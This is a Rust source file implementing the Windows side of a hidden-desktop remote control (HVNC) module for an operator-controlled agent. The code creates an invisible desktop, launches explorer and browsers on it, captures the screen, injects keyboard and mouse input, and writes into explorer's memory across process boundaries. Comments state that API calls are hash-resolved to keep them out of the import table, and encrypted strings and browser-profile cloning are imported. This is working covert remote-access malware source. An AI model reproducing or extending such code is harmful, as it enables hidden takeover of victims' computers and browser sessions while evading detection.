// src/agent/hvnc/imp.rs
//
// BLUF: Windows runtime for the HVNC session. One worker thread owns the
// hidden desktop: it creates it (CreateDesktopW), binds itself to it
// (SetThreadDesktop), seeds explorer + browsers, captures frames with
// BitBlt, injects input with SendInput, syncs the clipboard and
// force-shows browser helper windows. The desktop is never switched to,
// so the visible user session shows nothing.
//
// All Win32 calls are resolved lazily by export hash (win_resolve) so the
// HVNC API set never appears in the agent's import table. This file is
// the ONLY place HVNC unsafe FFI lives; the protocol layer in the parent
// module is pure and host-tested.
//
// Threading model: the operator command handlers (start/stop/input/...)
// run on the tokio command loop and talk to the worker over a std::mpsc
// channel. SendInput and clipboard calls MUST run on the worker thread:
// input and clipboard are per-desktop, and the worker is the only thread
// bound to the hidden desktop.

#![cfg(target_os = "windows")]
#![allow(non_snake_case)]

use super::{
    clone_profile_subset, expand_env_path, format_clip_line, format_event_line, format_frame_line,
    is_autoshow_class, BrowserKind, FrameMeta, HvncConfig, HvncMachine, InputEvent, ViewRect,
    EVENT_ERROR, EVENT_STARTED, EVENT_STOPPED,
};
use crate::agent::injection::win_resolve::{fnv1a_32, resolve_ptr};
use crate::common::CommandResponse;
use crate::strcrypt_rt;
use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use strcrypt::aes_str;

macro_rules! wapi {
    ($module:expr, $name:expr, $sig:ty) => {{
        static CELL: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *CELL.get_or_init(|| resolve_ptr($module, fnv1a_32($name)));
        if p == 0 {
            None
        } else {
            Some(unsafe { std::mem::transmute::<usize, $sig>(p) })
        }
    }};
}

use std::ffi::c_void;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

// ── Lazy Win32 resolution ──────────────────────────────────────────────

/// Resolve `name` from `module` once and transmute it to the given fn
/// pointer type. Returns None when the export is missing (older Windows).

type HWND = *mut c_void;
type HDESK = *mut c_void;
type HDC = *mut c_void;
type HANDLE = *mut c_void;
type HGDIOBJ = *mut c_void;

// OS-fixed constants (winuser.h / wingdi.h / winbase.h).
const DESKTOP_ALL_ACCESS: u32 = 0x000F_01FF;
const SM_CXSCREEN: i32 = 0;
const SM_CYSCREEN: i32 = 1;
/// Win32 RECT for window geometry (capture compositing).
#[repr(C)]
#[derive(Clone, Copy)]
struct WndRect {
    left: i32,
    top: i32,
    right: i32,
    bottom: i32,
}

const PW_RENDERFULLCONTENT: u32 = 2;

/// Point in screen coordinates (input targeting).
#[repr(C)]
#[derive(Clone, Copy)]
struct POINT {
    x: i32,
    y: i32,
}

// Posted-message input injection (hidden-desktop safe; SendInput is not).
const WM_KEYDOWN: u32 = 0x0100;
const WM_KEYUP: u32 = 0x0101;
const WM_CHAR: u32 = 0x0102;
const WM_MOUSEMOVE: u32 = 0x0200;
const WM_LBUTTONDOWN: u32 = 0x0201;
const WM_LBUTTONUP: u32 = 0x0202;
const WM_LBUTTONDBLCLK: u32 = 0x0203;
const WM_RBUTTONDOWN: u32 = 0x0204;
const WM_RBUTTONUP: u32 = 0x0205;
const WM_MBUTTONDOWN: u32 = 0x0207;
const WM_MBUTTONUP: u32 = 0x0208;
const WM_MOUSEWHEEL: u32 = 0x020A;
const WM_CONTEXTMENU: u32 = 0x007B;
// ListView command messages: posted button input never selects items (the
// listview consults real button state), but LVM_* COMMANDS are honored,
// so a click on a shell view can select its item programmatically.
const VK_RETURN: u32 = 0x0D;
const LVM_FIRST: u32 = 0x1000;
const LVM_HITTEST: u32 = LVM_FIRST + 18;
const LVM_SETITEMSTATE: u32 = LVM_FIRST + 43;
const LVM_GETNEXTITEM: u32 = LVM_FIRST + 12;
const LVIS_FOCUSED: u32 = 0x0001;
const LVIS_SELECTED: u32 = 0x0002;

#[repr(C)]
struct LvHitTestInfo {
    pt: POINT,
    flags: u32,
    i_item: i32,
}

#[repr(C)]
struct LvItem {
    mask: u32,
    i_item: i32,
    i_sub_item: i32,
    state: u32,
    state_mask: u32,
    psz_text: *mut u16,
    cch_text_max: i32,
    i_image: i32,
    l_param: isize,
    i_indent: i32,
}

type FnFindWindowExW = unsafe extern "system" fn(HWND, HWND, *const u16, *const u16) -> HWND;

/// LVM_* messages must reach the SysListView32 itself. The input target
/// resolved from a screen point is often the SHELLDLL_DefView parent (or
/// even Progman), which answers pointer-carrying LVM with the unhandled
/// default. Descend to the real listview when there is one.
unsafe fn resolve_listview(hwnd: HWND) -> HWND {
    if hwnd.is_null() {
        return hwnd;
    }
    let find = match wapi!(b"user32.dll\x00", b"FindWindowExW", FnFindWindowExW) {
        Some(f) => f,
        None => return hwnd,
    };
    let wlv = to_wide("SysListView32");
    let wdv = to_wide("SHELLDLL_DefView");
    let lv = find(
        hwnd,
        std::ptr::null_mut(),
        wlv.as_ptr(),
        std::ptr::null_mut(),
    );
    if !lv.is_null() {
        return lv;
    }
    let dv = find(
        hwnd,
        std::ptr::null_mut(),
        wdv.as_ptr(),
        std::ptr::null_mut(),
    );
    if !dv.is_null() {
        let lv2 = find(dv, std::ptr::null_mut(), wlv.as_ptr(), std::ptr::null_mut());
        if !lv2.is_null() {
            return lv2;
        }
    }
    hwnd
}

/// Programmatically select the listview item under a client-space point.
///
/// The desktop SysListView32 belongs to explorer.exe, and pointer-carrying
/// LVM messages dereference their LPARAM in the RECEIVER's address space.
/// A local buffer therefore neither selects nor fails cleanly: the shell's
/// comctl32 reads/writes whatever happens to sit at that numeric address
/// (heap corruption, or an explorer AV at comctl32!listview). The parameter
/// structs must be allocated inside the OWNING process (VirtualAllocEx +
/// WriteProcessMemory/ReadProcessMemory) and only that remote address may
/// be passed as LPARAM. Returns true when an item under the point was
/// actually selected.
unsafe fn select_listview_item_at(hwnd: HWND, cx: i32, cy: i32) -> bool {
    let hwnd = resolve_listview(hwnd);
    let send = match wapi!(b"user32.dll\x00", b"SendMessageW", FnSendMessageW) {
        Some(f) => f,
        None => return false,
    };
    let rp = match RemoteProc::open_for(hwnd, 4096) {
        Some(r) => r,
        None => return false,
    };
    let mut ht = LvHitTestInfo {
        pt: POINT { x: cx, y: cy },
        flags: 0,
        i_item: -1,
    };
    if !rp.write_any(&mut ht) {
        return false;
    }
    let idx = send(hwnd, LVM_HITTEST, 0, rp.addr as isize);
    if idx < 0 {
        return false;
    }
    let mut back = [0u8; 16];
    let i_item = if rp.read(&mut back) {
        i32::from_le_bytes([back[12], back[13], back[14], back[15]])
    } else {
        -1
    };
    if i_item < 0 {
        return false;
    }
    let mut item = LvItem {
        mask: 8, // LVIF_STATE
        i_item: idx as i32,
        i_sub_item: 0,
        state: LVIS_SELECTED | LVIS_FOCUSED,
        state_mask: LVIS_SELECTED | LVIS_FOCUSED,
        psz_text: std::ptr::null_mut(),
        cch_text_max: 0,
        i_image: 0,
        l_param: 0,
        i_indent: 0,
    };
    if !rp.write_any(&mut item) {
        return false;
    }
    let ok = send(hwnd, LVM_SETITEMSTATE, idx as usize, rp.addr as isize) != 0;
    ok
}

type FnSendMessageW = unsafe extern "system" fn(HWND, u32, usize, isize) -> isize;
type FnSetFocus = unsafe extern "system" fn(HWND) -> HWND;
type FnAttachThreadInput = unsafe extern "system" fn(u32, u32, i32) -> i32;
type FnGetParent = unsafe extern "system" fn(HWND) -> HWND;
type FnGetWindowThreadProcessId = unsafe extern "system" fn(HWND, *mut u32) -> u32;
type FnCloseHandle = unsafe extern "system" fn(HANDLE) -> i32;
type FnVirtualAllocEx = unsafe extern "system" fn(HANDLE, *mut u8, usize, u32, u32) -> *mut u8;
type FnVirtualFreeEx = unsafe extern "system" fn(HANDLE, *mut u8, usize, u32) -> i32;
type FnWriteProcessMemory =
    unsafe extern "system" fn(HANDLE, *mut u8, *const u8, usize, *mut usize) -> i32;
type FnReadProcessMemory =
    unsafe extern "system" fn(HANDLE, *const u8, *mut u8, usize, *mut usize) -> i32;

const PROCESS_VM_OPERATION: u32 = 0x0008;
const PROCESS_VM_WRITE: u32 = 0x0020;
const PROCESS_VM_READ: u32 = 0x0010;
const PROCESS_QUERY_INFORMATION: u32 = 0x0400;
const MEM_COMMIT: u32 = 0x1000;
const MEM_RESERVE: u32 = 0x2000;
const PAGE_READWRITE: u32 = 0x04;
const MEM_RELEASE: u32 = 0x8000;

/// Scratch buffer allocated inside another process for pointer-carrying
/// window messages. Frees itself on drop; every step is guarded so a
/// failure here can never degenerate into a wild LPARAM.
struct RemoteProc {
    proc: HANDLE,
    addr: *mut u8,
}

impl RemoteProc {
    unsafe fn open_for(hwnd: HWND, size: usize) -> Option<RemoteProc> {
        let gwt = wapi!(
            b"user32.dll\x00",
            b"GetWindowThreadProcessId",
            FnGetWindowThreadProcessId
        )?;
        let open = wapi!(b"kernel32.dll\x00", b"OpenProcess", FnOpenProcess)?;
        let alloc = wapi!(b"kernel32.dll\x00", b"VirtualAllocEx", FnVirtualAllocEx)?;
        let mut pid: u32 = 0;
        if gwt(hwnd, &mut pid) == 0 || pid == 0 {
            return None;
        }
        let access =
            PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION;
        let proc = open(access, 0, pid);
        if proc.is_null() {
            return None;
        }
        let addr = alloc(
            proc,
            std::ptr::null_mut(),
            size,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        );
        if addr.is_null() {
            if let Some(close) = wapi!(b"kernel32.dll\x00", b"CloseHandle", FnCloseHandle) {
                let _ = close(proc);
            }
            return None;
        }
        Some(RemoteProc { proc, addr })
    }

    unsafe fn write_any<T>(&self, v: &mut T) -> bool {
        let bytes =
            std::slice::from_raw_parts_mut(v as *mut T as *mut u8, std::mem::size_of::<T>());
        self.write(bytes)
    }

    unsafe fn write(&self, data: &[u8]) -> bool {
        let wpm = match wapi!(
            b"kernel32.dll\x00",
            b"WriteProcessMemory",
            FnWriteProcessMemory
        ) {
            Some(f) => f,
            None => return false,
        };
        let mut n: usize = 0;
        wpm(self.proc, self.addr, data.as_ptr(), data.len(), &mut n) != 0 && n == data.len()
    }

    unsafe fn read(&self, out: &mut [u8]) -> bool {
        self.read_at(self.addr, out)
    }

    /// Read from an arbitrary address in the target process (e.g. the
    /// item PIDL behind a listview lParam, which lives in the shell
    /// heap, not in our scratch page).
    unsafe fn read_at(&self, addr: *const u8, out: &mut [u8]) -> bool {
        let rpm = match wapi!(
            b"kernel32.dll\x00",
            b"ReadProcessMemory",
            FnReadProcessMemory
        ) {
            Some(f) => f,
            None => return false,
        };
        let mut n: usize = 0;
        rpm(self.proc, addr, out.as_mut_ptr(), out.len(), &mut n) != 0 && n == out.len()
    }
}

impl Drop for RemoteProc {
    fn drop(&mut self) {
        unsafe {
            if let Some(f) = wapi!(b"kernel32.dll\x00", b"VirtualFreeEx", FnVirtualFreeEx) {
                let _ = f(self.proc, self.addr, 0, MEM_RELEASE);
            }
            if let Some(c) = wapi!(b"kernel32.dll\x00", b"CloseHandle", FnCloseHandle) {
                let _ = c(self.proc);
            }
        }
    }
}

type FnCoInit = unsafe extern "system" fn(*mut c_void, u32) -> i32;
type FnCoUninit = unsafe extern "system" fn();
type FnSHGetDesktopFolder = unsafe extern "system" fn(*mut *mut c_void) -> i32;
type FnIUnknownRelease = unsafe extern "system" fn(*mut c_void) -> u32;
type FnEnumObjects = unsafe extern "system" fn(
    *mut c_void, // psf
    *mut c_void, // hwndOwner
    u32,         // SHCONTF
    *mut *mut c_void,
) -> i32;
type FnEnumNext = unsafe extern "system" fn(
    *mut c_void, // enum
    u32,         // celt
    *mut *mut u8,
    *mut u32,
) -> i32;
// NOTE: GetDisplayNameOf has NO hwndOwner parameter:
// (this, pidl, uFlags, pName). A phantom hwnd shifts every argument
// and crashes inside windows.storage.dll.
type FnGetDisplayNameOf = unsafe extern "system" fn(
    *mut c_void, // psf (this)
    *const u8,   // pidl
    u32,         // SHGDN
    *mut StrRet,
) -> i32;
type FnCoTaskMemFree = unsafe extern "system" fn(*mut c_void);

/// Native STRRET is uType (4) + 4 bytes padding + a 260-byte union
/// (LPWSTR makes the union 8-aligned), i.e. 268 bytes total with the
/// payload starting at offset 8. Getting this wrong overflows the
/// stack buffer when the shell writes cStr[260].
#[repr(C)]
struct StrRet {
    u_type: u32,
    _pad: u32,
    data: [u8; 260],
}

/// Extract the display name out of a STRRET the shell filled in OUR
/// process (SHGetDesktopFolder is in-proc, so WSTR pointers are local).
unsafe fn strret_string(sr: &StrRet, pidl: *const u8) -> Option<String> {
    match sr.u_type {
        0 => {
            let pw = usize::from_le_bytes(sr.data[..8].try_into().ok()?) as *const u16;
            if pw.is_null() {
                return None;
            }
            let mut len = 0usize;
            while *pw.add(len) != 0 && len < 4096 {
                len += 1;
            }
            let slice = std::slice::from_raw_parts(pw, len);
            Some(String::from_utf16_lossy(slice))
        }
        1 => {
            let off = u32::from_le_bytes(sr.data[..4].try_into().ok()?) as usize;
            let base = pidl as usize + off;
            let mut s = Vec::new();
            for i in 0..4096 {
                let b = *(base as *const u8).add(i);
                if b == 0 {
                    break;
                }
                s.push(b);
            }
            Some(String::from_utf8_lossy(&s).to_string())
        }
        _ => {
            let mut s = Vec::new();
            for i in 0..260 {
                let b = sr.data[i];
                if b == 0 {
                    break;
                }
                s.push(b);
            }
            Some(String::from_utf8_lossy(&s).to_string())
        }
    }
}

/// Read the display text of the listview item (remote LVM_GETITEMTEXTW).
unsafe fn remote_item_text(rp: &RemoteProc, hwnd: HWND, idx: isize) -> Option<String> {
    let send = wapi!(b"user32.dll\x00", b"SendMessageW", FnSendMessageW)?;
    let mut buf_off = 64usize; // scratch page: struct at 0, text at +64
    let text_cap = 256usize;
    if rp.addr as usize + buf_off + text_cap * 2 > rp.addr as usize + 4096 {
        return None;
    }
    let mut item = LvItem {
        mask: 1, // LVIF_TEXT
        i_item: idx as i32,
        i_sub_item: 0,
        state: 0,
        state_mask: 0,
        psz_text: (rp.addr as usize + buf_off) as *mut u16,
        cch_text_max: text_cap as i32,
        i_image: 0,
        l_param: 0,
        i_indent: 0,
    };
    if !rp.write_any(&mut item) {
        return None;
    }
    let ret = send(hwnd, 0x1073, idx as usize, rp.addr as isize);
    let mut raw = vec![0u8; text_cap * 2];
    if !rp.read_at((rp.addr as usize + buf_off) as *const u8, &mut raw) {
        return None;
    }
    let n = (ret as usize).min(text_cap);
    let n = if n == 0 {
        // Fall back to the NUL scan if the return was 0.
        let mut m = 0usize;
        while m < text_cap && u16::from_le_bytes([raw[m * 2], raw[m * 2 + 1]]) != 0 {
            m += 1;
        }
        m
    } else {
        n
    };
    let utf16: Vec<u16> = (0..n)
        .map(|i| u16::from_le_bytes([raw[i * 2], raw[i * 2 + 1]]))
        .collect();
    let s = String::from_utf16_lossy(&utf16);
    Some(s)
}

/// Find a child of the desktop folder by display name; returns its
/// shell parsing name (SHGDN_FORPARSING) for use as an explorer
/// command line ("C:\..." for files, "::{...}" for shell objects).
unsafe fn desktop_child_parsing_name(name: &str) -> Option<String> {
    let get_desk = wapi!(
        b"shell32.dll\x00",
        b"SHGetDesktopFolder",
        FnSHGetDesktopFolder
    )?;
    let mut psf: *mut c_void = std::ptr::null_mut();
    let hr = get_desk(&mut psf);
    if hr < 0 || psf.is_null() {
        return None;
    }
    let found;
    let vt = *(psf as *const *const *const c_void);
    let rel_psf: FnIUnknownRelease = std::mem::transmute(*vt.add(2));
    let enum_objects: FnEnumObjects = std::mem::transmute(*vt.add(4));
    let get_name: FnGetDisplayNameOf = std::mem::transmute(*vt.add(11));
    let co_free = wapi!(b"ole32.dll\x00", b"CoTaskMemFree", FnCoTaskMemFree);
    let mut result: Option<String> = None;
    let mut pen: *mut c_void = std::ptr::null_mut();
    let hr = enum_objects(psf, std::ptr::null_mut(), 0xE0, &mut pen);
    let mut checked = 0u32;
    if hr >= 0 && !pen.is_null() {
        let evt = *(pen as *const *const *const c_void);
        let rel_en: FnIUnknownRelease = std::mem::transmute(*evt.add(2));
        let next: FnEnumNext = std::mem::transmute(*evt.add(3));
        for _ in 0..512 {
            let mut child: *mut u8 = std::ptr::null_mut();
            let mut got = 0u32;
            let hr = next(pen, 1, &mut child, &mut got);
            if hr != 0 || got == 0 || child.is_null() {
                break;
            }
            checked += 1;
            let mut sr = StrRet {
                u_type: 0,
                _pad: 0,
                data: [0u8; 260],
            };
            let hr = get_name(psf, child, 0, &mut sr);
            let mut matched = false;
            if hr >= 0 {
                if let Some(disp) = strret_string(&sr, child as *const u8) {
                    matched = disp.eq_ignore_ascii_case(name.trim_end_matches("\\u{0}"));
                }
            }
            if sr.u_type == 0 {
                let pw = usize::from_le_bytes(sr.data[..8].try_into().unwrap_or([0; 8]));
                if pw != 0 {
                    if let Some(f) = co_free {
                        f(pw as *mut c_void);
                    }
                }
            }
            if matched {
                // Parsing name, not the display name: what explorer can
                // open directly from the command line.
                let mut sr2 = StrRet {
                    u_type: 0,
                    _pad: 0,
                    data: [0u8; 260],
                };
                let hr2 = get_name(psf, child, 0x8000, &mut sr2);
                if hr2 >= 0 {
                    result = strret_string(&sr2, child as *const u8);
                }
                if sr2.u_type == 0 {
                    let pw = usize::from_le_bytes(sr2.data[..8].try_into().unwrap_or([0; 8]));
                    if pw != 0 {
                        if let Some(f) = co_free {
                            f(pw as *mut c_void);
                        }
                    }
                }
            }
            if let Some(f) = co_free {
                f(child as *mut c_void);
            }
            if result.is_some() {
                break;
            }
        }
        let _ = rel_en(pen);
    }
    let _ = rel_psf(psf);
    found = result;
    found
}

/// Desktop name of the active HVNC session, set in worker_init, so the
/// item-open path can launch explorer on the hidden desktop via the
/// STARTUPINFOW lpDesktop trick even though CreateProcess inherits the
/// process (default) desktop, not the worker thread's.
static ACTIVE_DESKTOP: Mutex<Option<String>> = Mutex::new(None);

/// Open a desktop item: resolve its shell parsing name
/// (SHGDN_FORPARSING) and launch it with explorer on the hidden
/// desktop. explorer is the generic shell launcher -- folders open,
/// executables run, documents open with their association -- and
/// CreateProcess with lpDesktop pins the new window to the hidden
/// desktop. (IContextMenu::InvokeCommand was tried first: it returns
/// S_OK, but the shell opens the resulting window on the interactive
/// desktop, invisible to the stream.)
unsafe fn shell_open_item(rp: &RemoteProc, hwnd: HWND, idx: isize) -> bool {
    let co_init = match wapi!(b"ole32.dll\x00", b"CoInitializeEx", FnCoInit) {
        Some(f) => f,
        None => return false,
    };
    let co_uninit = wapi!(b"ole32.dll\x00", b"CoUninitialize", FnCoUninit);
    let get_desk = match wapi!(
        b"shell32.dll\x00",
        b"SHGetDesktopFolder",
        FnSHGetDesktopFolder
    ) {
        Some(f) => f,
        None => return false,
    };
    // MTA: an STA on the worker thread deadlocks the moment the shell
    // marshals a callback back to us (the worker never pumps messages).
    let init_hr = co_init(std::ptr::null_mut(), 0); // COINIT_MULTITHREADED
    if init_hr < 0 {
        return false;
    }
    let result = (|| -> Option<String> {
        let text = remote_item_text(rp, hwnd, idx)?;
        if text.is_empty() {
            return None;
        }
        desktop_child_parsing_name(&text)
    })();
    if init_hr == 0 {
        if let Some(f) = co_uninit {
            f();
        }
    }
    let parsing = match result {
        Some(p) => p,
        None => return false,
    };
    let desk = match ACTIVE_DESKTOP.lock() {
        Ok(g) => g.clone(),
        Err(_) => None,
    };
    let desk = match desk {
        Some(d) => d,
        None => {
            return false;
        }
    };
    // A shell parsing name can never contain a double quote on Windows,
    // so quoting is safe. explorer forwards to the per-desktop explorer
    // instance when one is seeded there.
    let cmdline = format!("explorer.exe \"{}\"", parsing);
    let pids = Arc::new(Mutex::new(Vec::new()));
    let ok = launch_on_desktop(&desk, &cmdline, &pids).is_ok();
    ok
}

/// Open the shell-view item at a point. Local-pointer LVM is unsafe
/// cross-process (see above), so: prove the point hits a listview item
/// with a remote HITTEST, make sure that item is selected, give the view
/// keyboard focus (the worker thread shares the hidden desktop), and send
/// VK_RETURN to the view and its parent DefView - the shell view opens
/// its selection on Enter once focused. Returns false when there is no
/// item under the point.
unsafe fn open_listview_selection(hwnd: HWND, cx: i32, cy: i32) -> bool {
    let hwnd = resolve_listview(hwnd);
    let send = match wapi!(b"user32.dll\x00", b"SendMessageW", FnSendMessageW) {
        Some(f) => f,
        None => return false,
    };
    let rp = match RemoteProc::open_for(hwnd, 4096) {
        Some(r) => r,
        None => return false,
    };
    // Gate: only proceed when the point genuinely hits a listview item.
    let mut ht = LvHitTestInfo {
        pt: POINT { x: cx, y: cy },
        flags: 0,
        i_item: -1,
    };
    if !rp.write_any(&mut ht) {
        return false;
    }
    let idx = send(hwnd, LVM_HITTEST, 0, rp.addr as isize);
    if idx < 0 {
        return false;
    }
    let mut back = [0u8; 16];
    let i_item = if rp.read(&mut back) {
        i32::from_le_bytes([back[12], back[13], back[14], back[15]])
    } else {
        -1
    };
    if i_item < 0 {
        return false;
    }
    // Ensure the hit item is selected (the single-click select may have
    // raced the view creation or targeted a different window).
    let sel_now = send(hwnd, LVM_GETNEXTITEM, usize::MAX, 0x0002);
    if sel_now != idx {
        let mut item = LvItem {
            mask: 8, // LVIF_STATE
            i_item: idx as i32,
            i_sub_item: 0,
            state: LVIS_SELECTED | LVIS_FOCUSED,
            state_mask: LVIS_SELECTED | LVIS_FOCUSED,
            psz_text: std::ptr::null_mut(),
            cch_text_max: 0,
            i_image: 0,
            l_param: 0,
            i_indent: 0,
        };
        if !rp.write_any(&mut item) {
            return false;
        }
        let sok = send(hwnd, LVM_SETITEMSTATE, idx as usize, rp.addr as isize);
        if sok == 0 {
            return false;
        }
    }
    // Open the selection: the shell view only honors Enter while it
    // holds keyboard focus - a bare NM_RETURN from an unfocused view is
    // ignored, and posted WM_LBUTTONDBLCLK is ignored for lack of real
    // button state. The worker thread is attached to the hidden desktop,
    // so SetFocus on the view sticks; then send VK_RETURN to the view
    // AND its parent DefView (build-dependent routing), then key-up.
    // Primary: parsing-name launch on the hidden desktop (works for
    // folders, exes, shortcuts, documents). Fall back to focus+Enter.
    if shell_open_item(&rp, hwnd, idx) {
        return true;
    }
    // SetFocus to another thread's window is silently dropped unless the
    // threads share an input queue - attach the worker to the shell
    // thread for the duration of the open so focus (and the Enter that
    // follows it) lands on the view. This mirrors how interactive HVNC
    // implementations drive a background desktop's shell.
    let setfocus = match wapi!(b"user32.dll ", b"SetFocus", FnSetFocus) {
        Some(f) => f,
        None => return false,
    };
    let gwt = match wapi!(
        b"user32.dll ",
        b"GetWindowThreadProcessId",
        FnGetWindowThreadProcessId
    ) {
        Some(f) => f,
        None => return false,
    };
    let gettid = match wapi!(
        b"kernel32.dll ",
        b"GetCurrentThreadId",
        FnGetCurrentThreadId
    ) {
        Some(f) => f,
        None => return false,
    };
    let attach = wapi!(b"user32.dll ", b"AttachThreadInput", FnAttachThreadInput);
    let our_tid = gettid();
    let mut shell_pid = 0u32;
    let shell_tid = gwt(hwnd, &mut shell_pid);
    let attached = match attach {
        Some(f) if shell_tid != 0 => f(our_tid, shell_tid, 1) != 0,
        _ => false,
    };
    let focus_ret = setfocus(hwnd);
    let kd_view = send(hwnd, WM_KEYDOWN, VK_RETURN as usize, 0);
    let parent = match wapi!(b"user32.dll ", b"GetParent", FnGetParent) {
        Some(f) => f(hwnd),
        None => std::ptr::null_mut(),
    };
    let kd_parent = if !parent.is_null() && parent != hwnd {
        send(parent, WM_KEYDOWN, VK_RETURN as usize, 0)
    } else {
        -1
    };
    let ku = send(hwnd, WM_KEYUP, VK_RETURN as usize, 0xC000_0000u32 as isize);
    // Also POST the Enter: direct SendMessage reaches the wndproc but
    // bypasses the shell's TranslateAccelerator/queue path, which is
    // where the desktop view actually services Return. Posted keys go
    // through explorer's own pump (we hold the attach so focus sticks
    // until the pump picks them up).
    let p_kd_view = post_message(hwnd, WM_KEYDOWN, VK_RETURN as usize, 0);
    let p_kd_parent = if !parent.is_null() && parent != hwnd {
        post_message(parent, WM_KEYDOWN, VK_RETURN as usize, 0)
    } else {
        -1
    };
    let p_ku = post_message(hwnd, WM_KEYUP, VK_RETURN as usize, 0xC000_0000u32 as isize);
    if attached {
        if let Some(f) = attach {
            let _ = f(our_tid, shell_tid, 0);
        }
    }
    true
}

unsafe fn post_message(hwnd: HWND, msg: u32, w: usize, l: isize) -> i32 {
    match wapi!(b"user32.dll ", b"PostMessageW", FnPostMessageW) {
        Some(post) => post(hwnd, msg, w, l),
        None => 0,
    }
}
const MK_LBUTTON: usize = 0x0001;
const MK_RBUTTON: usize = 0x0002;
const MK_MBUTTON: usize = 0x0010;
const GA_ROOT: u32 = 2;

const SRCCOPY: u32 = 0x00CC_0020;
const CAPTUREBLT: u32 = 0x4000_0000;
const BI_RGB: u32 = 0;
const DIB_RGB_COLORS: u32 = 0;
const SW_SHOW: i32 = 5;
const SWP_NOMOVE: u32 = 0x0002;
const SWP_NOSIZE: u32 = 0x0001;
const SWP_NOZORDER: u32 = 0x0004;
const SWP_SHOWWINDOW: u32 = 0x0040;
const CF_UNICODETEXT: u32 = 13;
const GMEM_MOVEABLE: u32 = 0x0002;
const CP_UTF8: u32 = 65001;
const INPUT_MOUSE: u32 = 0;
const INPUT_KEYBOARD: u32 = 1;
const MOUSEEVENTF_MOVE: u32 = 0x0001;
const MOUSEEVENTF_LEFTDOWN: u32 = 0x0002;
const MOUSEEVENTF_LEFTUP: u32 = 0x0004;
const MOUSEEVENTF_RIGHTDOWN: u32 = 0x0008;
const MOUSEEVENTF_RIGHTUP: u32 = 0x0010;
const MOUSEEVENTF_MIDDLEDOWN: u32 = 0x0020;
const MOUSEEVENTF_MIDDLEUP: u32 = 0x0040;
const MOUSEEVENTF_WHEEL: u32 = 0x0800;
const MOUSEEVENTF_ABSOLUTE: u32 = 0x8000;
const MOUSEEVENTF_VIRTUALDESK: u32 = 0x4000;
const KEYEVENTF_KEYUP: u32 = 0x0002;
const KEYEVENTF_UNICODE: u32 = 0x0004;
const PROCESS_TERMINATE: u32 = 0x0001;
const RRF_RT_REG_SZ: u32 = 0x0000_0002;
const HKEY_LOCAL_MACHINE: *mut c_void = 0x8000_0002u32 as usize as *mut c_void;

#[repr(C)]
struct STARTUPINFOW {
    cb: u32,
    lp_reserved: *mut u16,
    lp_desktop: *mut u16,
    lp_title: *mut u16,
    dw_x: u32,
    dw_y: u32,
    dw_x_size: u32,
    dw_y_size: u32,
    dw_x_count_chars: u32,
    dw_y_count_chars: u32,
    dw_fill_attribute: u32,
    dw_flags: u32,
    w_show_window: u16,
    cb_reserved2: u16,
    lp_reserved2: *mut u8,
    h_std_input: HANDLE,
    h_std_output: HANDLE,
    h_std_error: HANDLE,
}

#[repr(C)]
struct PROCESS_INFORMATION {
    h_process: HANDLE,
    h_thread: HANDLE,
    dw_process_id: u32,
    dw_thread_id: u32,
}

#[repr(C)]
#[derive(Clone, Copy)]
struct MOUSEINPUT {
    dx: i32,
    dy: i32,
    mouse_data: u32,
    dw_flags: u32,
    time: u32,
    dw_extra_info: usize,
}

#[repr(C)]
#[derive(Clone, Copy)]
struct KEYBDINPUT {
    w_vk: u16,
    w_scan: u16,
    dw_flags: u32,
    time: u32,
    dw_extra_info: usize,
}

#[repr(C)]
#[derive(Clone, Copy)]
union INPUTUNION {
    mi: MOUSEINPUT,
    ki: KEYBDINPUT,
}

#[repr(C)]
#[derive(Clone, Copy)]
struct INPUT {
    itype: u32,
    u: INPUTUNION,
}

#[repr(C)]
struct BITMAPINFOHEADER {
    bi_size: u32,
    bi_width: i32,
    bi_height: i32,
    bi_planes: u16,
    bi_bit_count: u16,
    bi_compression: u32,
    bi_size_image: u32,
    bi_x_pels_per_meter: i32,
    bi_y_pels_per_meter: i32,
    bi_clr_used: u32,
    bi_clr_important: u32,
}

#[repr(C)]
struct BITMAPINFO {
    bmi_header: BITMAPINFOHEADER,
    bmi_colors: [u32; 1],
}

fn to_wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

fn wide_to_string(p: *const u16) -> String {
    if p.is_null() {
        return String::new();
    }
    let mut len = 0usize;
    unsafe {
        while *p.add(len) != 0 {
            len += 1;
        }
        String::from_utf16_lossy(std::slice::from_raw_parts(p, len))
    }
}

// ── FFI wrappers (one per API, all hash-resolved) ──────────────────────

type FnCreateDesktopW =
    unsafe extern "system" fn(*const u16, *const u16, *mut c_void, u32, u32, *mut c_void) -> HDESK;
type FnSimpleHandle = unsafe extern "system" fn(HDESK) -> i32;
type FnGetThreadDesktop = unsafe extern "system" fn(u32) -> HDESK;
type FnGetCurrentThreadId = unsafe extern "system" fn() -> u32;
type FnGetDesktopWindow = unsafe extern "system" fn() -> HWND;
type FnGetDC = unsafe extern "system" fn(HWND) -> HDC;
type FnReleaseDC = unsafe extern "system" fn(HWND, HDC) -> i32;
type FnGetSystemMetrics = unsafe extern "system" fn(i32) -> i32;
type FnSendInput = unsafe extern "system" fn(u32, *const INPUT, i32) -> u32;
type FnEnumDesktopWindows =
    unsafe extern "system" fn(HDESK, unsafe extern "system" fn(HWND, isize) -> i32, isize) -> i32;
type FnGetClassNameW = unsafe extern "system" fn(HWND, *mut u16, i32) -> i32;
type FnHwndBool = unsafe extern "system" fn(HWND) -> i32;
type FnShowWindow = unsafe extern "system" fn(HWND, i32) -> i32;
type FnSetWindowPos = unsafe extern "system" fn(HWND, HWND, i32, i32, i32, i32, u32) -> i32;
type FnVoidBool = unsafe extern "system" fn() -> i32;
type FnGetClipboardData = unsafe extern "system" fn(u32) -> HANDLE;
type FnSetClipboardData = unsafe extern "system" fn(u32, HANDLE) -> HANDLE;
type FnGetClipboardSequenceNumber = unsafe extern "system" fn() -> u32;
type FnSetDpiContext = unsafe extern "system" fn(isize) -> i32;
type FnCreateProcessW = unsafe extern "system" fn(
    *const u16,
    *mut u16,
    *mut c_void,
    *mut c_void,
    i32,
    u32,
    *mut c_void,
    *const u16,
    *const STARTUPINFOW,
    *mut PROCESS_INFORMATION,
) -> i32;
